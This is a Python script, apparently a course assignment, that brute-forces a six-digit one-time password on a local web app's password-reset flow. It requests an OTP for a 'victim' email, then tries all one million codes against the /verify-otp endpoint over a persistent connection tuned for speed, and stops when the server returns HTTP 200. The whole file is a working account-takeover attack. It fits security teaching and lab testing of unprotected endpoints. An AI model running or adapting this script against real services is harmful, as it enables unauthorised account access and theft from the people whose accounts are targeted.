"""
Assignment 3 - Part B(ii): OTP Brute-Force Script
Iterates OTPs 000000-999999 and POSTs each to the unprotected /verify-otp endpoint.
Stops on HTTP 200 (success).

Uses http.client directly so the script reuses a single persistent TCP connection
(HTTP keep-alive), avoiding Windows ephemeral-port exhaustion and maximising speed.
"""

import http.client
import urllib.parse
import json
import time

# Configuration
HOST  = "127.0.0.1"
PORT  = 5000
EMAIL = "victim@example.com"
STEP  = 1000   # print progress every N attempts

# Step 1: trigger OTP generation
print("[*] Requesting OTP for:", EMAIL)
trigger_conn = http.client.HTTPConnection(HOST, PORT, timeout=10)
body = urllib.parse.urlencode({"email": EMAIL})
trigger_conn.request(
    "POST", "/forgot-otp", body=body,
    headers={"Content-Type": "application/x-www-form-urlencoded"}
)
resp = trigger_conn.getresponse()
print(f"[*] Server response: {resp.status} -- {resp.read().decode()[:60]}")
trigger_conn.close()
print()

# Step 2: brute-force loop over a single persistent connection
print("[*] Starting brute-force (000000 -> 999999) ...")
start     = time.time()
found_otp = None
conn      = http.client.HTTPConnection(HOST, PORT, timeout=10)

for i in range(1_000_000):          # 000000 to 999999
    candidate = str(i).zfill(6)     # zero-pad to exactly 6 digits
    payload   = urllib.parse.urlencode({"email": EMAIL, "otp": candidate})

    # Reuse the same TCP connection for every request
    conn.request(
        "POST", "/verify-otp", body=payload,
        headers={
            "Content-Type": "application/x-www-form-urlencoded",
            "Connection": "keep-alive",
        }
    )
    response     = conn.getresponse()
    status_code  = response.status
    raw_body     = response.read()    # must read fully before next request

    # Progress indicator every STEP attempts
    if i % STEP == 0:
        elapsed = time.time() - start
        rate    = i / elapsed if elapsed > 0 else 0
        print(f"    Trying {candidate} ... ({i} attempts, {rate:.0f} req/s)")

    # Success: HTTP 200 means the OTP matched
    if status_code == 200:
        found_otp     = candidate
        response_body = raw_body
        break

conn.close()

# Step 3: report results
elapsed = time.time() - start

if found_otp:
    print()
    print("=" * 55)
    print("  [+] SUCCESS!")
    print(f"  [+] Recovered OTP : {found_otp}")
    print(f"  [+] Attempts made : {int(found_otp) + 1}")
    print(f"  [+] Elapsed time  : {elapsed:.2f} seconds")
    try:
        print(f"  [+] Server reply  : {json.loads(response_body)}")
    except Exception:
        print(f"  [+] Server reply  : {response_body.decode()[:80]}")
    print("=" * 55)
else:
    print()
    print("[-] OTP not found in range 000000-999999.")
    print(f"    Elapsed: {elapsed:.2f}s")
